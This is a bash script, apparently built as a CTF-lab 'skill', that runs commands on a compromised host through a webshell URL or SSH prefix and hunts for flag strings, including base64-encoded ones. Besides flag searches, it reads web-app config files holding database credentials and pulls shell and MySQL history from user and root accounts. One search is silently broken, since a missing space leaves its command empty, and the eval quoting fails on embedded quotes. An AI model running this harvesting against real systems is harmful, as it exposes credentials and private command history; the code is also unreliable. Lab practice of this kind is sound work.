#!/usr/bin/env bash
# =============================================================================
# Argus Shell Skill: flag_hunter.sh
# Bounded multi-vector flag search through a webshell or SSH foothold.
# Usage: flag_hunter.sh <executor_url_or_cmd_prefix>
# Peels base64 layers and matches ICSS{...}, THM{...}, FLAG{...}, CTF{...}, OWASP{...}.
# Authorized labs only.
# =============================================================================
set -uo pipefail

EXEC_PREFIX="${1:-}"
if [[ -z "$EXEC_PREFIX" ]]; then
    echo "usage: $0 <url-prefix-or-cmd-prefix>" >&2
    exit 2
fi

run() {
    local cmd="${1:-}"
    if [[ "$EXEC_PREFIX" == http* ]]; then
        curl -sS --max-time 25 --get --data-urlencode "c=$cmd" "$EXEC_PREFIX" 2>/dev/null || true
    else
        eval "$EXEC_PREFIX '$cmd'" 2>/dev/null || true
    fi
}

FLAG_RE='(ICSS|THM|FLAG|CTF|OWASP|PICOCTF|HACK|CYBER|SEC)\{[^}\r\n]{2,200}\}'
FOUND=0

hunt() {
    local label="${1:-}"; local cmd="${2:-}"
    local out; out="$(run "$cmd")" || return 0
    local flags; flags="$(echo "$out" | grep -Eo "$FLAG_RE" | sort -u)"
    if [[ -n "$flags" ]]; then
        while IFS= read -r f; do
            [ -z "$f" ] && continue
            echo "flag.hunter	found	$label	$f"
            FOUND=$((FOUND + 1))
        done <<< "$flags"
    fi
    # try base64 peel
    local b64; b64="$(echo "$out" | grep -Eo '[A-Za-z0-9+/]{20,}={0,2}' | sort -u | head -20)"
    if [[ -n "$b64" ]]; then
        while IFS= read -r tok; do
            local dec; dec="$(echo "$tok" | base64 -d 2>/dev/null)"
            if echo "$dec" | grep -Eq "$FLAG_RE"; then
                echo "flag.hunter	base64	$label	$(echo "$dec" | grep -Eo "$FLAG_RE" | head -1)"
                FOUND=$((FOUND + 1))
            fi
        done <<< "$b64"
    fi
}

echo "[flag_hunter] executor=$EXEC_PREFIX"

hunt "flag_files"   'find / -xdev -iname "*flag*" 2>/dev/null | grep -vE "^/(proc|sys|usr/share|usr/lib)" | head -30'
hunt "common_paths" 'cat /home/*/user.txt /home/*/flag* /root/flag.txt /root/root.txt /flag /flag.txt 2>&1'
hunt "web_flags"    'cat /var/www/html/hackable/flags/*.php 2>/dev/null; ls -la /var/www/html/hackable/flags 2>&1'
hunt "config"       'cat /var/www/html/config/config.inc.php /var/www/html/config/*.bak 2>&1 | head -60'
hunt "history"      'cat ~/.bash_history ~/.zsh_history ~/.mysql_history /root/.bash_history 2>/dev/null | tail -80'
hunt "recent"       'find / -xdev -newermt "2026-12-01" -type f 2>/dev/null | grep -vE "^/(proc|sys|dev|run)" | head -60'
hunt "grep_prefixes"'timeout 20 grep -rEIl "ICSS\{|THM\{|FLAG\{|flag\{|CTF\{|HTB\{|OWASP\{" /var/www /etc /opt /srv /home /tmp /var/log /var/lib/php /var/backups 2>/dev/null | head -20'

echo "[flag_hunter] done flags_found=$FOUND"
